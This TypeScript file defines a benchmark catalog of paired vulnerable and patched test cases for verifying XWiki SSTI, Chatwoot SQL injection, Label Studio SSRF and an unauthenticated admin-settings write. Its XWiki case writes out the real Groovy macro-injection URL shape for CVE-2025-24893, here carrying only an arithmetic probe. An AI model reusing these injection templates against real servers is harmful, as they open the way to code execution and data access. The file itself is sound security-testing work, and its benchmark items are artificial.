/**
 * Oracle Upper-Bound non-AuthZ / unauthenticated-access catalog (`$0` LLM verifier-ceiling specs).
 *
 * Split out of `upper-bound-cases.ts` (which stays under its 800-LOC cap) and registered by
 * `scripts/oracle-upper-bound.ts` behind `--suite non-authz|all` (the default remains the AuthZ catalog).
 *
 * Every route below is source-verified against the warm-farm trees (`<farmDir>/repos/<app>[-clean]`) and the public
 * upstream advisories:
 *
 * - XWiki 15.10.10 / 15.10.11: the `Main.SolrSearch` / `Main.SolrSearchMacros` RSS renderer evaluates guest-supplied
 *   macro text (CVE-2025-24893, SSTI); 15.10.11 is the clean twin that escapes it. The host mints the arithmetic
 *   challenge, so no probe string is carried by the spec.
 * - Chatwoot: `POST /api/v1/accounts/:accountId/contacts/filter` interpolates filter values into the SQL predicate
 *   (CVE-2026-44706 / CVE-2025-21628); the clean twin parameterizes the same filter payload.
 * - Label Studio: the project import-from-URL path fetches a caller-supplied URL server-side (CVE-2023-47116); the
 *   clean twin routes the same import through the guarded `tasks_from_url` validation. The host mints the OOB
 *   carrier, so the spec never contains a callback host.
 * - The unauthenticated admin-settings surface (`app: unauth-admin`, the farm's dedicated CWE-306 twin): `PUT
 *   /api/admin/settings` mutates a server-owned setting from an anonymous caller. The clean twin enforces a session
 *   guard on the write while leaving the read public, so the same Mode-D trace yields a persisted delta on the
 *   vulnerable instance and a write denial on the clean twin.
 *
 * Turn scripts are deterministic, structural, credential-free, and driven only by host-settled `ctx.prove.*` calls
 * (Mode D) plus runtime-resolved seeds. Bodies are plain benign data; the UNTOUCHED confirmation kernel decides every
 * verdict. `expectedConfirmed` is `true` for vulnerable variants and `false` for clean twins (`0` FP is the bar).
 */
import type { JsonRecord, SynthChainStep } from './synth-llm/types.ts'
import {
  seedValue,
  type FarmFields,
  type UpperBoundCaseSpec,
  type UpperBoundRuntime,
  type UpperBoundVariant,
} from './upper-bound-cases.ts'

/** Kernel custody families exercised by this catalog (plus the dedicated CWE-306 missing-auth model). */
export const NONAUTHZ_ORACLE_FAMILIES: ReadonlySet<string> = new Set([
  'compute_expr',
  'query_differential',
  'oob_custody',
  'missing_authentication',
])

/** `verify_finding` oracle ids pinned by the non-AuthZ Mode-D traces. */
export const NONAUTHZ_ORACLE_IDS: ReadonlySet<string> = new Set(['ssti', 'sqli_boolean', 'ssrf'])

/**
 * A host-settled Mode-D trace: every arm is executed by the host (`ctx.prove.*`); the script itself never reports a
 * verdict. `oracle` pins the non-AuthZ `verify_finding` routing when the proof family needs it; the unauthenticated
 * mutation trace settles through the universal `ctx.prove.mutation` host executor instead.
 */
export function nonauthzProveScript(
  calls: ReadonlyArray<readonly [method: string, args: JsonRecord]>,
  title: string,
  oracle?: string,
): SynthChainStep {
  const script = [
    `// kovo upper-bound Mode-D non-AuthZ trace: ${title}`,
    'export default async function verify(ctx) {',
    ...calls.map(([method, args]) => `  await ctx.prove.${method}(${JSON.stringify(args)})`),
    `  return ctx.summary({ title: ${JSON.stringify(title)} })`,
    '}',
    '',
  ].join('\n')
  return { tool: 'verify_finding', args: { script, title, ...(oracle ? { oracle } : {}) } }
}

/** Same spec on the vulnerable instance and on its clean twin (`state/<app>-clean`). */
function nonauthzTwinPair(id: string, fields: FarmFields): UpperBoundCaseSpec[] {
  const variant = (v: UpperBoundVariant): UpperBoundCaseSpec => ({
    ...fields,
    id: `${id}-${v}`,
    variant: v,
    target: 'farm',
    expectedConfirmed: v === 'vuln',
  })
  return [variant('vuln'), variant('clean')]
}

const JSON_HEADERS = Object.freeze({ 'content-type': 'application/json' })

// ---------------------------------------------------------------------------------------------
// XWiki 15.10.10 / 15.10.11 — guest SolrSearch macro SSTI (CVE-2025-24893; compute_expr / ssti)
// ---------------------------------------------------------------------------------------------

const XWIKI_SOLR_SEARCH = '/xwiki/bin/get/Main/SolrSearch'
const XWIKI_SOLR_MACROS = '/xwiki/bin/view/Main/SolrSearchMacros'

/**
 * The RSS renderer evaluates `text` after the surrounding async/groovy macro context; the host substitutes only the
 * arithmetic challenge (`{{expr}}` -> `operandA*operandB`), so this spec never carries a probe expression.
 */
const XWIKI_GROOVY_OPEN = '{{async async=false}}{{groovy}}'
const XWIKI_GROOVY_CLOSE = '{{/groovy}}{{/async}}'

function xwikiSolrText(challenge: string): string {
  return (
    `${XWIKI_SOLR_SEARCH}?media=rss&text=}}}` +
    XWIKI_GROOVY_OPEN +
    `println(${challenge})` +
    XWIKI_GROOVY_CLOSE
  )
}

const XWIKI_SOLR_SSTI: FarmFields = {
  app: 'xwiki',
  oracleFamily: 'compute_expr',
  protocol: 'rest',
  mode: 'D',
  summary:
    'Guest SolrSearch RSS renderer evaluates a host-minted arithmetic challenge (CVE-2025-24893 SSTI)',
  endpoints: [
    ['GET', XWIKI_SOLR_SEARCH],
    ['GET', XWIKI_SOLR_MACROS],
  ],
  turns: () => [
    nonauthzProveScript(
      [
        [
          'injection',
          {
            method: 'GET',
            control: xwikiSolrText('"kovo-benign-control"'),
            probe: xwikiSolrText('{{expr}}'),
            expressionFamily: 'ssti',
            vulnClass: 'ssti',
          },
        ],
      ],
      'Guest SolrSearch macro evaluates a host-minted arithmetic challenge',
      'ssti',
    ),
  ],
}

// ---------------------------------------------------------------------------------------------
// Chatwoot — contacts filter SQL injection (CVE-2026-44706; query_differential / sqli_boolean)
// ---------------------------------------------------------------------------------------------

const CONTACTS_FILTER = '/api/v1/accounts/:accountId/contacts/filter'

function chatwootFilterPayload(value: string): JsonRecord {
  return {
    payload: [
      {
        attribute_key: 'last_activity_at',
        filter_operator: 'is_greater_than',
        values: [value],
        query_operator: null,
      },
    ],
  }
}

/** One boolean-differential arm on the contacts filter (same route, only the filter value differs). */
function chatwootFilterArm(path: string, value: string): JsonRecord {
  return {
    target: path,
    options: {
      method: 'POST',
      headers: JSON_HEADERS,
      body: JSON.stringify(chatwootFilterPayload(value)),
    },
  }
}

const CHATWOOT_CONTACTS_FILTER_SQLI: FarmFields = {
  app: 'chatwoot',
  oracleFamily: 'query_differential',
  protocol: 'rest',
  mode: 'D',
  summary:
    'Contacts filter interpolates a host-minted boolean challenge into its SQL predicate (CVE-2026-44706)',
  endpoints: [
    ['POST', CONTACTS_FILTER],
    ['GET', '/api/v1/accounts/:accountId/contacts'],
  ],
  turns: (rt: UpperBoundRuntime) => {
    const account = seedValue(
      rt,
      'private_seed_object.account_id',
      seedValue(rt, 'org_a_owner.account_id', '1'),
    )
    const path = `/api/v1/accounts/${account}/contacts/filter`
    return [
      nonauthzProveScript(
        [
          [
            'boolean_or_timing_diff',
            {
              mode: 'boolean',
              baseline: chatwootFilterArm(path, '{{boolBase}}'),
              control: chatwootFilterArm(path, '{{boolTrue}}'),
              variant: chatwootFilterArm(path, '{{boolFalse}}'),
              booleanBase: '2024-01-01',
              booleanStyle: 'single_quote',
              vulnClass: 'sqli_boolean',
            },
          ],
        ],
        'Contacts filter differs between host-minted true and false predicates',
        'sqli_boolean',
      ),
    ]
  },
}

// ---------------------------------------------------------------------------------------------
// Label Studio — import-from-URL SSRF (CVE-2023-47116; oob_custody / ssrf)
// ---------------------------------------------------------------------------------------------

const LABEL_STUDIO_IMPORT = '/api/projects/:projectId/import'

const LABEL_STUDIO_SSRF_OOB: FarmFields = {
  app: 'label-studio',
  oracleFamily: 'oob_custody',
  protocol: 'rest',
  mode: 'D',
  summary:
    'Project import-from-URL fetches a host-minted OOB carrier server-side (CVE-2023-47116 SSRF)',
  endpoints: [
    ['POST', LABEL_STUDIO_IMPORT],
    ['POST', '/api/webhooks'],
    ['POST', '/api/tasks/:taskId/annotations'],
  ],
  turns: (rt: UpperBoundRuntime) => {
    const project = seedValue(rt, 'private_seed_object.id', '1')
    return [
      nonauthzProveScript(
        [
          [
            'oob',
            {
              inject: {
                target: `/api/projects/${project}/import`,
                method: 'POST',
                headers: JSON_HEADERS,
                body: JSON.stringify([{ url: '{{canaryUrl}}' }]),
                as: rt.roles.victim,
              },
              vulnClass: 'ssrf',
            },
          ],
        ],
        'Import-from-URL performs a server-side fetch of the host-minted canary',
        'ssrf',
      ),
    ]
  },
}

// ---------------------------------------------------------------------------------------------
// Unauthenticated admin-settings mutation (CWE-306; missing_authentication)
// ---------------------------------------------------------------------------------------------

const UNAUTH_ADMIN_SETTINGS = '/api/admin/settings'

const UNAUTH_ADMIN_MUTATION: FarmFields = {
  app: 'unauth-admin',
  oracleFamily: 'missing_authentication',
  protocol: 'rest',
  mode: 'D',
  summary:
    'Anonymous PUT flips a server-owned admin setting through the unauthenticated settings surface (CWE-306)',
  endpoints: [
    ['GET', UNAUTH_ADMIN_SETTINGS],
    ['PUT', UNAUTH_ADMIN_SETTINGS],
  ],
  turns: () => [
    nonauthzProveScript(
      [
        [
          'mutation',
          {
            readRoute: UNAUTH_ADMIN_SETTINGS,
            readMethod: 'GET',
            mutation: {
              method: 'PUT',
              path: UNAUTH_ADMIN_SETTINGS,
              headers: JSON_HEADERS,
              body: JSON.stringify({ maintenanceMode: true }),
            },
            fieldPath: 'maintenanceMode',
            impactClass: 'other',
          },
        ],
      ],
      'Anonymous caller persists a server-owned admin setting',
    ),
  ],
}

/**
 * Non-AuthZ / unauthenticated-access warm-farm cases: four paired vuln + clean-twin specs (`expectedConfirmed:
 * false` on every clean twin, `0` FP). Selected by `--suite non-authz|all`.
 */
export const NONAUTHZ_UPPER_BOUND_CASES: readonly UpperBoundCaseSpec[] = Object.freeze([
  ...nonauthzTwinPair('xwiki-solr-ssti', XWIKI_SOLR_SSTI),
  ...nonauthzTwinPair('chatwoot-contacts-filter-sqli', CHATWOOT_CONTACTS_FILTER_SQLI),
  ...nonauthzTwinPair('label-studio-ssrf-oob', LABEL_STUDIO_SSRF_OOB),
  ...nonauthzTwinPair('unauth-admin-mutation-cwe306', UNAUTH_ADMIN_MUTATION),
])
